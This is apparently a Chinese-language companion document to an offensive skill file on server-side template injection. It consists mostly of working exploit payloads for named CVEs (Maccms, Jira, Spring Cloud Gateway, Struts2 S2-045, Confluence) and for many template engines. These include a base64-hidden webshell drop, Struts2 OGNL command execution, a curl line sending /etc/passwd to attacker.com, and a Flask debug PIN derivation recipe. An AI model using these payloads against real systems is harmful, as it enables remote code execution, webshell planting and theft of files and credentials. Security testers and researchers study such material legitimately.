# SSTI — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含更多 CVE 案例、PHP 模板利用以及表达式语言交叉场景。

---

## 1. CVE 案例：Maccms 8.x PHP 模板 Eval

Maccms（一款中文 CMS）在搜索功能中使用 `eval()` 处理模板变量：

**攻击路径**：`/vod-search` 端点将用户输入传入模板求值。

```
# Step 1: Identify injection point
GET /index.php?m=vod-search&wd={if-A:phpinfo()}{endif-A}

# Step 2: Write webshell (bypass quote filtering via base64):
GET /index.php?m=vod-search&wd={if-A:eval(base64_decode('ZmlsZV9wdXRfY29udGVudHMoJ3NoZWxsLnBocCcsJzw/cGhwIGV2YWwoJF9QT1NUW2FdKTs/PicpOw=='))}{endif-A}
# base64 decodes to: file_put_contents('shell.php','<?php eval($_POST[a]);?>');

# Step 3: Access webshell
POST /shell.php
a=system('id');
```

**关键技巧**：使用 base64 编码绕过模板上下文中的引号/特殊字符过滤。

---

## 2. CVE 案例：Atlassian Jira SSTI（CVE-2019-11581）

Jira 的“联系管理员”表单会在主题/正文中处理模板表达式：

**前置条件**：必须启用“Contact Administrators Form”；必须配置 SMTP。

```
# Step 1: Navigate to /secure/ContactAdministrators!default.jspa
# Step 2: In the subject or message field, inject:
$i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('id')

# Step 3: Submit the form
# Step 4: Check email queue or admin notification for command output
```

**注意**：输出出现在发送给管理员的邮件中，而不是 HTTP 响应中。监控出站邮件或使用 OOB 技术（DNS/HTTP 回调）。

---

## 3. Spring Cloud Gateway SpEL 注入（CVE-2022-22947）

Spring Cloud Gateway 的 actuator 端点允许在过滤器参数中添加带 SpEL 表达式的路由：

```bash
# Add malicious route:
POST /actuator/gateway/routes/pwn HTTP/1.1
Content-Type: application/json

{
  "id": "pwn",
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "X-Pwn",
      "value": "#{T(java.lang.Runtime).getRuntime().exec('id')}"
    }
  }],
  "uri": "http://example.com",
  "predicates": [{"name": "Path", "args": {"_genkey_0": "/pwn/**"}}]
}

# Refresh to apply:
POST /actuator/gateway/refresh

# Trigger:
GET /pwn/anything
# Check X-Pwn response header for command output
```

另见专门的 [expression-language-injection](../expression-language-injection/SKILL.md) 技能，深入了解 SpEL/OGNL。

---

## 4. Struts2 OGNL → RCE（S2-045 / CVE-2017-5638）

带有 OGNL 表达式的 Content-Type 请求头会在 Struts2 的 multipart 解析器中触发求值：

```
Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

另见 [expression-language-injection](../expression-language-injection/SKILL.md) 获取完整的 OGNL 讲解。

---

## 5. Confluence OGNL 注入（CVE-2021-26084）

Confluence Server 的 `createpage-entervariables.action` 会在查询参数中对 OGNL 求值：

```bash
# Probe:
curl -X POST 'https://TARGET/pages/createpage-entervariables.action' \
  -d 'queryString=\u0027%2b{3*3}%2b\u0027'
# If response contains "9" → confirmed

# RCE:
curl -X POST 'https://TARGET/pages/createpage-entervariables.action' \
  -d 'queryString=\u0027%2b{Class.forName("java.lang.Runtime").getMethod("exec",Class.forName("java.lang.String")).invoke(Class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}%2b\u0027'
```

---

## 6. SSTI vs EL 注入 — 何时交叉参考

| 指标 | 前往 |
|---|---|
| `{{7*7}}` 返回 49，Python 错误堆栈 | 留在本文件（Jinja2/Twig SSTI） |
| `${7*7}` 返回 49，Java 堆栈 | [expression-language-injection](../expression-language-injection/SKILL.md) |
| `%{7*7}` 返回 49，Struts2 报错 | [expression-language-injection](../expression-language-injection/SKILL.md) |
| `{if-A:...}` 风格的模板语法 | PHP CMS 模板 eval（本文件，场景 1） |

---

## 7. 更多模板引擎 — ASP.NET Razor

```csharp
// Detection
@(1+2)    // Returns 3

// Code execution block
@{
    var proc = new System.Diagnostics.Process();
    proc.StartInfo.FileName = "cmd.exe";
    proc.StartInfo.Arguments = "/c whoami";
    proc.StartInfo.RedirectStandardOutput = true;
    proc.StartInfo.UseShellExecute = false;
    proc.Start();
    var output = proc.StandardOutput.ReadToEnd();
}
<p>@output</p>
```

---

## 8. 更多模板引擎 — Elixir EEx/LEEx/HEEx

```elixir
# Basic detection
<%= 7*7 %>

# Command execution
<%= elem(System.shell("id"), 0) %>
<%= System.cmd("cat", ["/etc/passwd"]) |> elem(0) %>

# File read
<%= File.read!("/etc/passwd") %>

# Error-based detection
<%= elem(System.shell("invalid_cmd"), 1) %>

# Boolean-based
<%= if elem(System.shell("test -f /etc/passwd"), 1) == 0, do: "EXISTS", else: "NOPE" %>

# Time-based
<%= System.shell("sleep 5") %>
```

---

## 9. 更多模板引擎 — PHP 引擎

### Smarty（版本很关键）
```php
// Smarty 2.x (deprecated but still found)
{php}system('id');{/php}

// Smarty 3.x+ ({php} removed, use tags)
{system('id')}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}

// Self-reading
{self::getStreamVariable("file:///etc/passwd")}
```

### Latte（Nette 框架）
```
{php system('id')}
{='id'|system}
```

### Blade（Laravel）— 服务端极少可被利用
```
// Raw output (if user controls template source)
{!! system('id') !!}
// @php directive
@php system('id') @endphp
```

### Plates（PHP）
```php
<?php system('id') ?>
// Plates uses raw PHP, so any PHP in template = RCE
```

---

## 10. 更多模板引擎 — JavaScript 技术栈

### 通用的 Node.js 利用链
```javascript
// Works across many JS template engines:
global.process.mainModule.require('child_process').execSync('id').toString()
```

### Pug（原 Jade）
```
// Detection
#{7*7}

// RCE
#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").execSync("id").toString();return sh}()}
```

### Handlebars（较旧版本的 RCE 利用链）
```javascript
// Requires prototype pollution or specific Handlebars version
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Nunjucks
```
// Detection
{{7*7}}

// RCE
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

### EJS
```javascript
// Detection: <% %> tags
<%= 7*7 %>

// RCE
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
```

### Lodash（_.template）
```javascript
// Detection
${7*7}

// RCE
${global.process.mainModule.require('child_process').execSync('id')}
```

---

## 11. 通用 SSTI 检测与盲注技术

### 通用检测 Payload
```
${{<%[%'"}}%\.
```
这会在大多数模板引擎中触发错误，通过错误信息暴露引擎类型。

### 数学检测
```
{{7*7}}     → Jinja2, Twig, Nunjucks
${7*7}      → FreeMarker, Velocity, EJS, Lodash
<%= 7*7 %>  → ERB, EJS, EEx
#{7*7}      → Pug, Slim
@(7*7)      → Razor
{7*7}       → Smarty
(1/0).zxy   → Error-based detection
```

### 盲 SSTI（无回显）
```
# Boolean-based: compare response length/content for true vs false conditions
{{(3*4/2)==6}}  vs  {{(3*4/2)==7}}

# Time-based (Jinja2):
{% for i in range(10000000) %}{% endfor %}

# OOB (out-of-band):
# Jinja2: {{''.__class__.__mro__[1].__subclasses__()[X]('curl attacker.com/'+open('/etc/passwd').read(),shell=True)}}
```

### Flask 调试 PIN 计算
当启用 Flask 调试模式时，根据泄露的文件计算 PIN：
```
Required values:
1. username: /etc/passwd → find flask process owner
2. modname: usually "flask.app"
3. appname: usually "Flask"
4. modpath: /path/to/flask/app.py (from error page)
5. MAC address: /sys/class/net/eth0/address → convert to decimal
6. machine-id: /etc/machine-id + /proc/sys/kernel/random/boot_id + /proc/self/cgroup (first hex after last /)

Combine: md5(mac + machine_id) → first 9 digits = PIN
```
